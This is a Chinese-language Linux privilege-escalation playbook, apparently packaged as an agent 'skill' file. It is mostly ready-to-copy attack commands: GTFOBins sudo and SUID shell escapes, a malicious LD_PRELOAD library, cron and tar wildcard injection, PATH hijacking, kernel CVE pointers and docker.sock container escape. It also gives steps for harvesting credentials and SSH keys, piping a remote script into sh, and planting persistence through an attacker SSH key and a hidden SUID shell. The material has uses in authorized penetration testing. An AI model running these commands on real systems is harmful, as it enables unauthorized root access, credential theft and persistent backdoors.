---
name: linux-privesc-playbook
description: "Linux 提权实战手册：拿到普通 shell 后按固定顺序排查。含信息收集命令、linpeas 用法、sudo/SUID/capabilities/cron/systemd/内核逐类手打、GTFOBins 速查、容器内提权、判定树和常见坑。每条命令可直接复制。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — Linux 提权 90% 靠三样：sudo 配置错、SUID 配错、cron 配错。先把这三个查完。

# Linux 提权 — 操作手册

## 用在哪

拿到 www-data / 普通用户 shell，目标是 root。

## 0. 前置：第一分钟

```bash
id
uname -a
cat /etc/os-release
sudo -l 2>/dev/null
```

`sudo -l` 是**第一优先**，能看当前用户能 sudo 跑什么。没有密码也可能出结果（NOPASSWD 配置）。

同时准备稳定 shell（避免一断就没）：

```bash
# 反弹 shell 升级为交互式
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

## 1. 信息收集（3 分钟）

```bash
# 系统与内核
uname -a
cat /proc/version
cat /etc/*release

# 用户
cat /etc/passwd | grep -v nologin
cat /etc/group
sudo -l
last | head

# 网络（找内网其他机器）
ip a
netstat -tunlp 2>/dev/null || ss -tunlp
cat /etc/hosts

# 家目录/敏感文件
ls -la /home /root 2>/dev/null
find / -name "*.txt" -o -name "*.conf" -o -name "*.bak" 2>/dev/null | head -50
```

```bash
# 定时任务
crontab -l 2>/dev/null
cat /etc/crontab 2>/dev/null
ls -la /etc/cron.* 2>/dev/null
ls -la /var/spool/cron 2>/dev/null

# 服务
systemctl list-units --type=service 2>/dev/null | head -30
```

## 2. 自动化（先跑，省时间）

```bash
# linpeas（最全）
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# 或下载后跑
./linpeas.sh -a 2>/dev/null | tee /tmp/peas.txt

# linux-exploit-suggester（内核漏洞）
./les.sh

# LinEnum
./LinEnum.sh -t
```

linpeas 输出里优先看标红的：
- `SUID - Check easy privesc`
- `Capabilities`
- `Cron jobs`
- `Sudo version`
- `Writable files in PATH`

## 3. sudo 提权（最高频）

### 3.1 查可 sudo 的命令

```bash
sudo -l
```

输出示例：
```
User www-data may run the following commands on host:
    (root) NOPASSWD: /usr/bin/vim
    (root) /usr/bin/find
```

### 3.2 GTFOBins 找利用（有 sudo 权限的命令直接查）

https://gtfobins.github.io/ 上搜命令名，看 `Sudo` 段。

常用速查（能 sudo 跑这些就等于 root）：

```bash
# vim
sudo vim -c ':!/bin/sh'

# find
sudo find / -exec /bin/sh \; -quit

# awk
sudo awk 'BEGIN {system("/bin/sh")}'

# python
sudo python3 -c 'import os;os.system("/bin/sh")'

# perl
sudo perl -e 'exec "/bin/sh";'

# less/man/more（进入后用 !sh）
sudo less /etc/passwd
!sh

# tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# env
sudo env /bin/sh

# tee（写 /etc/passwd）
echo 'root2:$6$xxx:0:0:root:/root:/bin/bash' | sudo tee -a /etc/passwd
```

### 3.3 sudo 版本漏洞

```bash
sudo --version
```

| 版本 | 漏洞 | 利用 |
|---|---|---|
| < 1.8.31p2 / 1.9.0-1.9.5p1 | CVE-2021-3156（Baron Samedit） | 无需密码直接 root |
| 任意（配置了 LD_PRELOAD 且 sudo 保留环境） | LD_PRELOAD | 见 3.4 |

CVE-2021-3156：

```bash
# 检查是否可打
sudoedit -s / 2>&1 | head -1
# 报错含 "sudoedit:" 且版本在范围内 = 可打
# 用现成 exp（github 搜 CVE-2021-3156）
```

### 3.4 LD_PRELOAD（sudo 保留环境变量时）

```bash
sudo -l | grep -i "env_keep.*LD_PRELOAD"
# 如果有，构造恶意 so

cat > /tmp/x.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
__attribute__((constructor)) void init() {
    setuid(0); setgid(0);
    system("/bin/sh");
}
EOF
gcc -fPIC -shared -o /tmp/x.so /tmp/x.c
sudo LD_PRELOAD=/tmp/x.so <任何 sudo 允许的命令>
```

## 4. SUID / SGID

```bash
# 找 SUID
find / -perm -4000 -type f 2>/dev/null

# 找 SGID
find / -perm -2000 -type f 2>/dev/null

# 两个都要
find / -perm -6000 -type f 2>/dev/null
```

对每个非常规 SUID 文件：

```bash
# 是什么
file /path/to/suid
strings /path/to/suid | grep -iE "sh|bash|system|exec|popen"

# 查 GTFOBins（SUID 段）
```

经典利用：

```bash
# SUID + bash（有 -p 参数）
/path/to/bash -p

# SUID + cp（覆盖 /etc/passwd）
/path/to/cp /tmp/newpasswd /etc/passwd

# SUID + find
/path/to/find . -exec /bin/sh -p \; -quit

# SUID + vim
/path/to/vim -c ':!/bin/sh'
```

**自写 SUID 程序**（源码审计）：

```c
// 看它调用了什么，如果用了 system() 且参数可控
system(argv[1]);  // 直接传 /bin/sh
```

## 5. Capabilities

```bash
getcap -r / 2>/dev/null
```

危险能力：

| capability | 利用 |
|---|---|
| `cap_setuid+ep` | `python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'` |
| `cap_setgid+ep` | 同上 |
| `cap_dac_read_search+ep` | 读任意文件（`cat /etc/shadow`） |
| `cap_dac_override+ep` | 写任意文件 |
| `cap_sys_admin+ep` | 挂载、容器逃逸 |
| `cap_sys_ptrace+ep` | 注入其他进程 |

```bash
# 例：python3 有 cap_setuid
getcap /usr/bin/python3
# /usr/bin/python3 = cap_setuid+ep
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'
```

## 6. Cron（高频）

```bash
# 看所有定时任务
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/
crontab -l
```

三个利用点：

### 6.1 脚本可写

```bash
# cron 里有个脚本由 root 跑
cat /etc/cron.d/backup
# */5 * * * * root /opt/backup.sh

ls -la /opt/backup.sh
# -rwxrwxrwx 1 root root  → 谁都能改

echo 'chmod +s /bin/bash' >> /opt/backup.sh
# 等 5 分钟
/bin/bash -p
```

### 6.2 目录可写 + 通配符注入

```bash
# cron: * * * * * root cd /opt/data && tar -czf /backup.tar.gz *
ls -ld /opt/data
# drwxrwxrwx  → 可写

# 在目录里创建恶意文件（tar 通配符注入）
cd /opt/data
echo 'chmod +s /bin/bash' > shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
# 等 cron 跑 tar
```

### 6.3 PATH 劫持

```bash
# cron 脚本里用了相对命令（没有绝对路径）
cat /etc/cron.d/x
# * * * * * root backup.sh

# 看 PATH
echo $PATH
# 如果 /tmp 或可写目录在 PATH 前面
echo -e '#!/bin/bash\nchmod +s /bin/bash' > /tmp/backup.sh
chmod +x /tmp/backup.sh
```

## 7. systemd 服务

```bash
# 找可写的 service 文件
find /etc/systemd/system /lib/systemd/system -writable -type f 2>/dev/null
ls -la /etc/systemd/system/*.service 2>/dev/null
```

改 `ExecStart` 指向自己的脚本：

```bash
cat /etc/systemd/system/myservice.service
# ExecStart=/opt/app/run.sh

# 如果 run.sh 可写
echo 'chmod +s /bin/bash' >> /opt/app/run.sh
systemctl restart myservice
```

## 8. 内核提权（最后手段）

```bash
uname -r
```

```bash
# 自动对照
./les.sh
# 或用 searchsploit
searchsploit linux kernel $(uname -r | cut -d- -f1)
```

常见：

| 内核 | 漏洞 |
|---|---|
| 5.8–5.16 | CVE-2022-0847（Dirty Pipe） |
| 4.14–5.19 | CVE-2023-0386（OverlayFS） |
| 3.x/4.x | Dirty COW |
| 2.6.22–3.9 | CVE-2014-1322 等 |

**警告**：内核 exp 可能 panic。生产环境先 `--check`。

## 9. 凭据

```bash
# 配置文件里的密码
grep -rEi "password|passwd|pwd" /var/www /opt /home 2>/dev/null | grep -v "\.js:" | head -30

# 数据库配置
cat /var/www/html/config.php 2>/dev/null
cat /var/www/html/.env 2>/dev/null
cat ~/.my.cnf 2>/dev/null

# SSH 密钥
ls -la ~/.ssh/
cat ~/.ssh/id_rsa 2>/dev/null

# 历史命令
cat ~/.bash_history
cat ~/.zsh_history

# 进程命令行（可能带密码）
ps aux | grep -iE "pass|mysql|redis"
```

## 10. 容器内提权

```bash
# 判断是否在容器
ls -la /.dockerenv 2>/dev/null
cat /proc/1/cgroup | grep -i docker

# 逃逸检查
capsh --print          # 看 capabilities
ls /var/run/docker.sock # docker socket 挂载了就能控宿主
mount | grep -E "proc|sys"  # 特权容器
```

常见逃逸：

```bash
# docker.sock 暴露
curl -s --unix-socket /var/run/docker.sock http://x/containers/json
# 直接起特权容器挂宿主
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host

# 特权容器 + cgroup release_agent
# 详见 container-escape skill
```

## 11. 判定树

```
sudo -l 有 NOPASSWD？
├─ 有 → GTFOBins 查该命令，直接 root
└─ 无 → sudo 版本有 CVE-2021-3156？
         ├─ 有 → 打 Baron Samedit
         └─ 无 → 继续

有非常规 SUID？
├─ 有 → GTFOBins 查 SUID 段
└─ 无 → 继续

getcap 有 cap_setuid/dac_override？
├─ 有 → 直接利用
└─ 无 → 继续

cron 脚本/目录可写？
├─ 有 → 改脚本等执行
└─ 无 → 继续

内核版本在漏洞范围？
├─ 是 → les.sh 找 exp，注意 panic 风险
└─ 否 → 找凭据（配置/历史/密钥）横向到别的机器
```

## 12. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| `sudo -l` 要密码 | 没 NOPASSWD | 找密码或换 SUID 路线 |
| SUID 找到但 GTFOBins 没列 | 自定义程序 | strings 看调用了什么，审计 |
| cron 改了没生效 | 时间没到/服务没跑 | 等一个周期，`systemctl status cron` |
| 内核 exp 报编译错 | 缺 gcc/头文件 | 静态编译好的 exp，或换用户态路线 |
| `bash -p` 不提权 | bash 有防护 | 用 `sh -p` 或换 SUID 路线 |
| linpeas 跑不了 | 无 curl/wget | 传上去再跑，或手工查 |
| 提权后 shell 卡 | TTY 问题 | `python3 -c 'import pty;pty.spawn("/bin/bash")'` |

## 13. 收尾

```bash
# 确认
id
whoami

# 留后门（授权内）
echo 'ssh-rsa AAAA... attacker' >> /root/.ssh/authorized_keys
# 或加 SUID
cp /bin/bash /tmp/.b && chmod +s /tmp/.b

# 取证
cat /etc/shadow
cat /root/.bash_history
```

报告要素：

1. **起点**：用户、权限、怎么进来的
2. **提权点**：具体是哪个 sudo 规则 / SUID / cron，附 `ls -la` 或 `sudo -l` 输出
3. **利用命令**：完整可复现
4. **结果**：`id` 输出证明
5. **修复**：针对该点（如"移除 /opt/backup.sh 的全局写权限"）

## 边界

- 内核提权有 panic 风险，生产先验证
- 加后门前确认授权包含持久化
- 读 shadow 只证明能读，不破解全量 hash
- 提权后清理自己创建的临时文件
